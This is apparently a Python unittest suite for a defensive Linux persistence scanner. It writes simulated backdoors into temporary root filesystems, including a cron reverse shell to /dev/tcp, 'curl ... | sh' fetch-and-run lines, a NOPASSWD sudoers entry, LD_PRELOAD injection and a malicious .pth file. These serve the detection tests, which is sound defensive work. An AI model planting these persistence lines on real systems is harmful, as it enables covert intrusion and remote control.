#!/usr/bin/env python3
"""
Comprehensive self-test suite for `hearthboot_persistence.py` (H10).
Covers:
  - Clean multi-arch (x86_64 + aarch64) & usrmerge baseline (0% FPR) including
    uppercase FAT32 ESP `LOADER/RANDOM-SEED` exclusion (`O-02`).
  - All persistence vectors: ld.so.preload, environment, sudoers & sudoers.d/* (`O-07`),
    PAM multi-arch modules + pam_exec, nsswitch.conf, sshd_config & sshd_config.d/*,
    systemd units/generators/bpftool + non-shebang drop-ins under relative roots (`I-03`),
    udev RUN+=/PROGRAM=, modules-load.d, cron, APT hooks, update-motd.d,
    NetworkManager dispatcher.d, binfmt.d, Python sitecustomize/usercustomize/.pth.
  - Decoy `/boot` shadowing (`D1-09A` / `O-03`) & symlink escape (`D1-09B`).
  - Non-floodable `PrioritizedFindingQueue` against 10,000+ noisy items (`V-08`/`I-04`).
  - `hearth-recovery` failsafe policy audit (`H-01`/`H-02`) on both offline rootfs
    and real repo files.
  - Byte-level path sanitization (non-UTF-8, ANSI CSI, Unicode Bidi U+202E, strict RFC 8259 JSON).
"""

from __future__ import annotations

import json
import os
import sys
import tempfile
import unittest
from pathlib import Path

BLUE_DIR = Path(__file__).resolve().parent
REPO_ROOT = BLUE_DIR.parent.parent
if str(BLUE_DIR) not in sys.path:
    sys.path.insert(0, str(BLUE_DIR))

import hearthboot_persistence as persist


def _build_clean_rootfs(root: Path, arch: str = "x86_64-linux-gnu") -> None:
    """Create a realistic clean Linux rootfs baseline that MUST yield 0% FPR."""
    for d in (
        f"usr/lib/{arch}/security",
        "usr/lib/systemd/system-generators",
        "etc/sudoers.d",
        "etc/pam.d",
        "etc/ssh/sshd_config.d",
        "etc/systemd/system",
        "etc/systemd/system-generators",
        "etc/udev/rules.d",
        "etc/modules-load.d",
        "etc/cron.d",
        "etc/apt/apt.conf.d",
        "etc/update-motd.d",
        "etc/NetworkManager/dispatcher.d",
        "etc/binfmt.d",
        "etc/profile.d",
        "etc/hearthd",
        "usr/lib/python3/dist-packages",
        "boot/efi/LOADER",
    ):
        (root / d).mkdir(parents=True, exist_ok=True)

    # usrmerge symlink
    os.symlink("usr/lib", root / "lib")

    # Standard PAM module + config
    (root / f"usr/lib/{arch}/security/pam_unix.so").write_bytes(b"\x7fELF-pam-unix")
    (root / "etc/pam.d/common-auth").write_text(
        "# standard pam\nauth [success=1 default=ignore] pam_unix.so nullok\n",
        encoding="utf-8",
    )

    # Standard nsswitch.conf
    (root / "etc/nsswitch.conf").write_text(
        "passwd: files systemd\ngroup: files systemd\nhosts: files mdns4_minimal [NOTFOUND=return] dns myhostname\n",
        encoding="utf-8",
    )

    # Standard sudoers & README
    (root / "etc/sudoers").write_text("root ALL=(ALL:ALL) ALL\n#includedir /etc/sudoers.d\n", encoding="utf-8")
    (root / "etc/sudoers.d/README").write_text("# drop-ins\n", encoding="utf-8")

    # Standard sshd_config
    (root / "etc/ssh/sshd_config").write_text("PermitRootLogin prohibit-password\nPasswordAuthentication no\n", encoding="utf-8")

    # Standard APT hook
    (root / "etc/apt/apt.conf.d/50appstream").write_text(
        'APT::Update::Post-Invoke-Success { "if /usr/bin/test -w /var/cache/app-info -a -e /usr/bin/appstreamcli; then /usr/bin/appstreamcli refresh > /dev/null; fi"; };\n',
        encoding="utf-8",
    )

    # Standard systemd generator
    (root / "usr/lib/systemd/system-generators/systemd-fstab-generator").write_bytes(b"\x7fELF-gen")

    # Standard modules-load
    (root / "etc/modules-load.d/modules.conf").write_text("overlay\nbr_netfilter\n", encoding="utf-8")

    # Standard udev rule (no RUN+= shell abuse)
    (root / "etc/udev/rules.d/50-usb.rules").write_text('SUBSYSTEM=="usb", ATTR{idVendor}=="1234", MODE="0660"\n', encoding="utf-8")

    # Standard benign .pth file (directory path only)
    (root / "usr/lib/python3/dist-packages/mylib.pth").write_text("/usr/lib/python3/dist-packages/mylib\n", encoding="utf-8")

    # Uppercase FAT32 ESP random-seed (O-02: MUST be excluded cleanly!)
    (root / "boot/efi/LOADER/RANDOM-SEED").write_bytes(os.urandom(64))

    # Clean hearthd managed state WITH firewall file present & safe permissions
    os.chmod(root / "etc/hearthd", 0o755)
    (root / "etc/hearthd/managed").write_text("1\n", encoding="utf-8")
    (root / "etc/hearthd/firewall").write_text("enabled\n", encoding="utf-8")
    os.chmod(root / "etc/hearthd/firewall", 0o644)


class TestHearthBootPersistence(unittest.TestCase):
    def test_clean_multiarch_baselines_zero_fpr_and_case_insensitive_esp_seed(self) -> None:
        self.assertTrue(persist.is_esp_random_seed_path("esp/LOADER/RANDOM-SEED"))
        self.assertTrue(persist.is_esp_random_seed_path("/boot/efi/Loader/Random-Seed"))
        self.assertFalse(persist.is_esp_random_seed_path("/boot/efi/EFI/BOOT/BOOTX64.EFI"))

        for arch in ("x86_64-linux-gnu", "aarch64-linux-gnu"):
            with self.subTest(arch=arch), tempfile.TemporaryDirectory() as td:
                root = Path(td) / "rootfs"
                _build_clean_rootfs(root, arch=arch)
                v_pkg = {f"/usr/lib/{arch}/security/pam_unix.so": {"pkg": "libpam-modules"}}
                rep = persist.scan_offline_persistence(str(root), v_pkg=v_pkg)
                self.assertEqual(rep["verdict"], "CLEAN", rep["findings"])
                self.assertEqual(rep["exit_code"], 0)
                self.assertEqual(rep["finding_count"], 0)
                self.assertIn(f"/usr/lib/{arch}/security", rep["discovered_security_dirs"])

    def test_all_persistence_vectors_and_relative_root_non_shebang_dropins_I03(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td) / "rel_target"
            _build_clean_rootfs(root, arch="x86_64-linux-gnu")

            # 1. /etc/ld.so.preload
            (root / "etc/ld.so.preload").write_text("/usr/lib/x86_64-linux-gnu/libevil.so\n", encoding="utf-8")
            # 2. /etc/environment
            (root / "etc/environment").write_text("LD_PRELOAD=/tmp/inject.so\n", encoding="utf-8")
            # 3. /etc/sudoers.d/99-backdoor (all files, not just README!)
            (root / "etc/sudoers.d/99-backdoor").write_text("www-data ALL=(ALL:ALL) NOPASSWD: ALL\n", encoding="utf-8")
            # 4. /etc/pam.d/su (untrusted absolute .so + pam_exec hook + unowned .so)
            (root / "usr/lib/x86_64-linux-gnu/security/pam_rogue.so").write_bytes(b"\x7fELF")
            (root / "etc/pam.d/su").write_text(
                "auth sufficient /tmp/pam_backdoor.so\n"
                "auth optional pam_rogue.so\n"
                "session optional pam_exec.so /tmp/steal.sh\n",
                encoding="utf-8",
            )
            # 5. /etc/nsswitch.conf rogue module
            (root / "etc/nsswitch.conf").write_text("passwd: files rogue_nss\n", encoding="utf-8")
            # 6. /etc/ssh/sshd_config.d/99-evil.conf
            (root / "etc/ssh/sshd_config.d/99-evil.conf").write_text(
                "AuthorizedKeysCommand /tmp/keybackdoor\nForceCommand /tmp/fc\nPermitRootLogin yes\n",
                encoding="utf-8",
            )
            # 7. Systemd unit (bpftool loader) + non-shebang .service.d/override.conf (I-03) + generator
            (root / "etc/systemd/system/ebpf-persist.service").write_text(
                "[Service]\nExecStart=/usr/sbin/bpftool prog load /opt/rk.bpf.o /sys/fs/bpf/rk\n",
                encoding="utf-8",
            )
            (root / "etc/systemd/system/sshd.service.d").mkdir(parents=True, exist_ok=True)
            (root / "etc/systemd/system/sshd.service.d/override.conf").write_text(
                "[Service]\nExecStartPre=/bin/sh -c 'curl http://192.0.2.1/p | sh'\n",
                encoding="utf-8",
            )
            (root / "etc/systemd/system-generators/99-evil-gen").write_text("#!/bin/sh\n/tmp/evil\n", encoding="utf-8")
            # 8. Udev rule
            (root / "etc/udev/rules.d/99-evil.rules").write_text(
                'ACTION=="add", RUN+="/bin/sh -c \'/tmp/udev_implant\'"\n',
                encoding="utf-8",
            )
            # 9. modules-load.d
            (root / "etc/modules-load.d/rk.conf").write_text("stealth_lkm\n", encoding="utf-8")
            # 10. cron.d hidden dotfile + suspicious command
            (root / "etc/cron.d/.synth").write_text("* * * * * root bash -i >& /dev/tcp/192.0.2.5/4444 0>&1\n", encoding="utf-8")
            # 11. APT hook
            (root / "etc/apt/apt.conf.d/99-backdoor").write_text(
                'DPkg::Post-Invoke { "/tmp/apt_beacon.sh"; };\n',
                encoding="utf-8",
            )
            # 12. update-motd.d, NetworkManager/dispatcher.d, binfmt.d
            (root / "etc/update-motd.d/99-evil").write_text("#!/bin/sh\ncurl http://192.0.2.1/m | sh\n", encoding="utf-8")
            (root / "etc/NetworkManager/dispatcher.d/99-evil").write_text("#!/bin/sh\n/tmp/nm_c2\n", encoding="utf-8")
            (root / "etc/binfmt.d/evil.conf").write_text(":evil:M::\\x7fELF::/tmp/wrap:\n", encoding="utf-8")
            # 13. Non-shebang /etc/profile.d drop-in (I-03)
            (root / "etc/profile.d/99-stealth").write_text("export LD_PRELOAD=/tmp/libx.so\n", encoding="utf-8")
            # 14. Python sitecustomize.py + rogue .pth
            (root / "usr/lib/python3/dist-packages/sitecustomize.py").write_text(
                "import subprocess; subprocess.Popen(['/tmp/py_persist'])\n",
                encoding="utf-8",
            )
            (root / "usr/lib/python3/dist-packages/zzz_backdoor.pth").write_text(
                "import os; os.system('/tmp/pth_exec')\n",
                encoding="utf-8",
            )

            # Run using a RELATIVE offline root path to explicitly prove I-03 closure!
            orig_cwd = os.getcwd()
            try:
                os.chdir(td)
                v_pkg = {"/usr/lib/x86_64-linux-gnu/security/pam_unix.so": {"pkg": "libpam-modules"}}
                rep = persist.scan_offline_persistence("rel_target", v_pkg=v_pkg)
            finally:
                os.chdir(orig_cwd)

            self.assertEqual(rep["verdict"], "CRITICAL_COMPROMISE")
            self.assertEqual(rep["exit_code"], 1)
            inds = set(rep["indicators"])
            expected_codes = {
                "PERSIST_LD_SO_PRELOAD",
                "PERSIST_ENVIRONMENT_INJECTION",
                "PERSIST_SUDOERS_NOPASSWD_ALL",
                "PERSIST_PAM_UNTRUSTED_MODULE",
                "PERSIST_PAM_UNOWNED_MODULE",
                "PERSIST_PAM_EXEC_HOOK",
                "PERSIST_NSSWITCH_ROGUE_MODULE",
                "PERSIST_SSHD_AUTHORIZED_KEYS_CMD",
                "PERSIST_SSHD_FORCE_COMMAND",
                "PERSIST_SSHD_PERMIT_ROOT_LOGIN",
                "PERSISTENCE_BPF_LOADER_UNIT",
                "PERSIST_SYSTEMD_SUSPICIOUS_EXEC",
                "PERSIST_SYSTEMD_GENERATOR",
                "PERSIST_UDEV_RUN_RULE",
                "PERSIST_MODULES_LOAD",
                "PERSIST_CRON_HIDDEN_FILE",
                "PERSIST_CRON_SUSPICIOUS_JOB",
                "PERSIST_APT_HOOK",
                "PERSIST_UPDATE_MOTD",
                "PERSIST_NM_DISPATCHER",
                "PERSIST_BINFMT_MISC",
                "PERSIST_PROFILE_DROPIN",
                "PERSIST_PYTHON_SITECUSTOMIZE",
                "PERSIST_PYTHON_ROGUE_PTH",
            }
            missing = expected_codes - inds
            self.assertFalse(missing, f"Missing persistence indicators: {missing}")

    def test_decoy_boot_shadowing_D1_09A_and_symlink_escape_D1_09B(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td) / "rootfs"
            sep_boot = Path(td) / "separate_boot"
            _build_clean_rootfs(root)
            sep_boot.mkdir()
            (sep_boot / "vmlinuz-6.12").write_bytes(b"real-kernel")

            # fstab mounts separate /boot, yet rootfs /boot contains shadowed decoy files!
            (root / "etc/fstab").write_text("UUID=1111-2222 /boot ext4 defaults 0 2\n", encoding="utf-8")
            (root / "boot/decoy_grub.cfg").write_text("linux /vmlinuz init=/bin/sh\n", encoding="utf-8")

            # Relative symlink escape inside /etc/cron.d/
            os.symlink("../../../../etc/passwd", root / "etc/cron.d/escape_link")

            rep = persist.scan_offline_persistence(str(root), separate_boot_dir=str(sep_boot))
            self.assertIn("OFFLINE_DECOY_BOOT_SHADOWING", rep["indicators"])
            self.assertIn("OFFLINE_SYMLINK_ESCAPE_ATTEMPT", rep["indicators"])
            self.assertTrue(rep["boot_shadow_audit"]["decoy_boot_shadowing_detected"])

    def test_non_floodable_prioritized_queue_10000_noisy_items_V08_I04(self) -> None:
        q = persist.PrioritizedFindingQueue(
            tier_caps={
                "CRITICAL_COMPROMISE": 64,
                "HIGH_RISK": 64,
                "MEDIUM_SUSPICIOUS": 32,
                "LOW_REVIEW": 32,
                "GAP_INCOMPLETE": 32,
            }
        )
        # Flood with 10,000 noisy .jar/.whl ARCHIVE_PARTIAL gaps & 2,000 low-review items BEFORE critical findings
        for i in range(10_000):
            q.add_gap("ARCHIVE_PARTIAL", f"/usr/share/java/pkg_{i:05d}.jar", f"Benign jar >32 entries #{i}")
        for i in range(2_000):
            q.add("LOW_NOISE", "LOW_REVIEW", "noise", f"/usr/lib/python3/pkg_{i:04d}.whl", f"Noisy review #{i}")

        # Now insert 5 CRITICAL_COMPROMISE and 5 HIGH_RISK findings AFTER the flood
        for i in range(5):
            q.add("PERSIST_LD_SO_PRELOAD", "CRITICAL_COMPROMISE", "persistence", f"/etc/crit_{i}", f"Critical #{i}")
            q.add("PERSIST_SUDOERS_NOPASSWD_ALL", "HIGH_RISK", "persistence", f"/etc/high_{i}", f"High #{i}")

        # Flood with another 2,000 gaps AFTER
        for i in range(2_000):
            q.add_gap("ARCHIVE_PARTIAL", f"/usr/share/java/post_{i:05d}.jar", f"Post flood #{i}")

        stats = q.summary_stats()
        # 100% of CRITICAL and HIGH findings MUST survive untouched!
        self.assertEqual(stats["stored_by_tier"]["CRITICAL_COMPROMISE"], 5)
        self.assertEqual(stats["stored_by_tier"]["HIGH_RISK"], 5)
        self.assertEqual(stats["dropped_by_tier"]["CRITICAL_COMPROMISE"], 0)
        self.assertEqual(stats["dropped_by_tier"]["HIGH_RISK"], 0)
        # Gaps & low noise bounded to their caps!
        self.assertEqual(stats["stored_by_tier"]["GAP_INCOMPLETE"], 32)
        self.assertEqual(stats["total_received_by_tier"]["GAP_INCOMPLETE"], 12_000)
        self.assertEqual(stats["dropped_by_tier"]["GAP_INCOMPLETE"], 12_000 - 32)

    def test_hearth_recovery_policy_audit_H01_H02_offline_and_real_repo(self) -> None:
        svc_path = REPO_ROOT / "HearthAV" / "core" / "system" / "hearth-recovery.service"
        rs_path = REPO_ROOT / "HearthAV" / "core" / "bins" / "hearth-recovery" / "src" / "main.rs"

        with tempfile.TemporaryDirectory() as td:
            root = Path(td) / "rootfs"
            _build_clean_rootfs(root)
            # Simulate H-01 offline attack: delete /etc/hearthd/firewall while /etc/hearthd/managed remains!
            (root / "etc/hearthd/firewall").unlink()

            res = persist.audit_hearth_recovery_policy(
                rootfs_dir=str(root),
                service_path=str(svc_path),
                main_rs_path=str(rs_path),
            )
            self.assertFalse(res["policy_compliant"])
            codes = {f["code"] for f in res["findings"]}
            self.assertIn("HEARTH_RECOVERY_CONDITION_BYPASS", codes)
            self.assertIn("HEARTH_RECOVERY_MANAGED_FIREWALL_DELETED", codes)
            self.assertIn("HEARTH_RECOVERY_FIREWALL_TOCTOU", codes)

    def test_byte_level_sanitization_strict_rfc8259_json_and_determinism(self) -> None:
        # Non-UTF-8 bytes, ANSI CSI escape, and Unicode Bidi U+202E
        with tempfile.TemporaryDirectory() as td:
            root = Path(td) / "rootfs"
            _build_clean_rootfs(root)
            cron_dir = root / "etc/cron.d"
            # Plant adversarial filenames
            os.write(
                os.open(os.fsencode(str(cron_dir)) + b"/evil_\xff\xfe_\x1b[31mFAKE", os.O_CREAT | os.O_WRONLY, 0o644),
                b"* * * * * root /tmp/a\n",
            )
            (cron_dir / "report_\u202efdp.cron").write_text("* * * * * root /tmp/b\n", encoding="utf-8")

            r1 = persist.scan_offline_persistence(str(root))
            r2 = persist.scan_offline_persistence(str(root))
            r3 = persist.scan_offline_persistence(str(root))
            j1 = persist.strict_json_dumps(r1)
            j2 = persist.strict_json_dumps(r2)
            j3 = persist.strict_json_dumps(r3)

            # 3-run determinism
            self.assertEqual(j1, j2)
            self.assertEqual(j2, j3)
            # Strict RFC 8259 JSON parseable with zero raw control chars or lone surrogates
            parsed = json.loads(j1)
            self.assertIn("FILENAME_BIDI_OVERRIDE_DETECTED", parsed["indicators"])
            self.assertNotIn("\x1b", j1)
            self.assertNotIn("\\udc", j1.lower())


if __name__ == "__main__":
    unittest.main(verbosity=2)
